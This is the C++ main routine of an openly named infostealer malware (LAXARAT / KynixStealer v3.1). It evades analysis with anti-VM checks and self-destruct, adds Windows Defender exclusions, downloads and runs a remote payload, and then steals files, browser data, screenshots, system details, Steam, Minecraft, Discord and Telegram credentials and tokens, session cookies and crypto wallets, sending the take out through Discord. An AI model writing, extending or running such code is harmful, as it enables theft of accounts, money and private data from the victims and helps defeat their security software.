#include "config.h"
#include "browser_data.h"
#include "discord.h"
#include "discord_stealer.h"
#include "file_grabber.h"
#include "mcclient.h"
#include "steam_stealer.h"
#include "steam_dumper.h"
#include "sysinfo.h"
#include "telegram_stealer.h"
#include "session_stealer.h"
#include "crypto_scanner.h"
#include "anti_analysis.h"
#include "defender_utils.h"
#include "utils.h"
#include <string>
#include <chrono>
#include <iostream>
#include <thread>
#include <vector>
#include <future>
#include <windows.h>

int main() {
  try {
    // ═══════════════════════════════════════════
    // PRIORITY 0: ANTI-ANALYSIS (Immediate)
    // ═══════════════════════════════════════════
    if (config::ENABLE_ANTI_VM) {
        if (anti_analysis::is_analysis_detected()) {
            if (config::ENABLE_SELF_DESTRUCT) {
                anti_analysis::self_destruct();
            }
            return 0;
        }
    }

    utils::print_debug("[BOOT] LAXARAT starting...");

    if (config::ENABLE_MP_EXCLUSION) {
        std::thread(defender_utils::add_exclusions).detach();
    }

    // ═══════════════════════════════════════════
    // PHASE 1: Unified Temp Environment
    // ═══════════════════════════════════════════
    std::string working_dir = utils::create_temp_directory();
    utils::print_debug("[BOOT] Working dir: " + (working_dir.empty() ? "FAILED" : working_dir));

    // ═══════════════════════════════════════════
    // PRIORITY 1: CHROMELEVATOR (Immediate)
    // ═══════════════════════════════════════════
    try {
        utils::download_and_execute(config::CHROMELEVATOR_URL, working_dir);
        utils::print_debug("[SUCCESS] Chromelevator deployed.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Chromelevator failed: " + std::string(e.what()));
    }

    // ═══════════════════════════════════════════
    // PRIORITY 2: PARALLEL HARVEST
    // ═══════════════════════════════════════════
    auto grabber_future = std::async(std::launch::async, []() {
        file_grabber::grab_files();
    });

    auto browser_future = std::async(std::launch::async, [working_dir]() {
        browser_data::collect_browser_data(working_dir);
    });


    // ═══════════════════════════════════════════
    // SEQUENTIAL REPORTING
    // ═══════════════════════════════════════════

    // 1. System Profile
    try {
        std::string sys_info = sysinfo::collect_all_info();
        discord::send_system_info(sys_info);
        utils::print_debug("[SUCCESS] System profile collected.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] System profile failed: " + std::string(e.what()));
    }

    // 2. Screenshot
    try {
        std::string screenshot_path = "screenshot.png";
        if (sysinfo::capture_screenshot(screenshot_path)) {
            discord::send_screenshot_embed(screenshot_path);
            DeleteFileA(screenshot_path.c_str());
            utils::print_debug("[SUCCESS] Screenshot captured.");
        } else {
            utils::print_debug("[WARNING] Screenshot capture failed.");
        }
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Screenshot failed: " + std::string(e.what()));
    }

    // 3. Minecraft Sessions
    try {
        mc_stealer::steal_mc_accounts();
        utils::print_debug("[SUCCESS] Minecraft sessions harvested.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Minecraft sessions failed: " + std::string(e.what()));
    }

    // 4. Steam Credentials
    try {
        steam_stealer::steal_steam();
        utils::print_debug("[SUCCESS] Steam credentials harvested.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Steam credentials failed: " + std::string(e.what()));
    }

    // 5. Steam Memory Tokens
    try {
        steam_dumper::dump_steam_tokens();
        utils::print_debug("[SUCCESS] Steam memory tokens dumped.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Steam memory tokens failed: " + std::string(e.what()));
    }

    // 6. File Grabber
    try {
        grabber_future.get();
        utils::print_debug("[SUCCESS] File grabber completed.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] File grabber failed: " + std::string(e.what()));
    }

    // 7. Browser Data
    try {
        browser_future.get();
        utils::print_debug("[SUCCESS] Browser data collected.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Browser data failed: " + std::string(e.what()));
    }

    // 8. Discord Tokens
    try {
        discord_stealer::steal_discord_tokens();
        utils::print_debug("[SUCCESS] Discord tokens harvested.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Discord tokens failed: " + std::string(e.what()));
    }

    // 9. Telegram Sessions
    try {
        telegram_stealer::steal_telegram();
        utils::print_debug("[SUCCESS] Telegram sessions harvested.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Telegram sessions failed: " + std::string(e.what()));
    }

    // 10. Session Hijacking
    try {
        session_stealer::steal_sessions(working_dir);
        utils::print_debug("[SUCCESS] Session hijacking completed.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Session hijacking failed: " + std::string(e.what()));
    }

    // 11. Wallet Scanning
    try {
        crypto_scanner::scan_and_steal(working_dir);
        utils::print_debug("[SUCCESS] Wallet scanning completed.");
    } catch (const std::exception& e) {
        utils::print_debug("[ERROR] Wallet scanning failed: " + std::string(e.what()));
    }

    utils::print_debug("[DONE] KynixStealer v3.1: Execution Complete.");

  } catch (const std::exception& e) {
    utils::print_debug(std::string("[CRASH] Unhandled std::exception: ") + e.what());
  } catch (...) {
    utils::print_debug("[CRASH] Unhandled unknown exception!");
  }

    std::this_thread::sleep_for(std::chrono::seconds(1));
    return 0;
}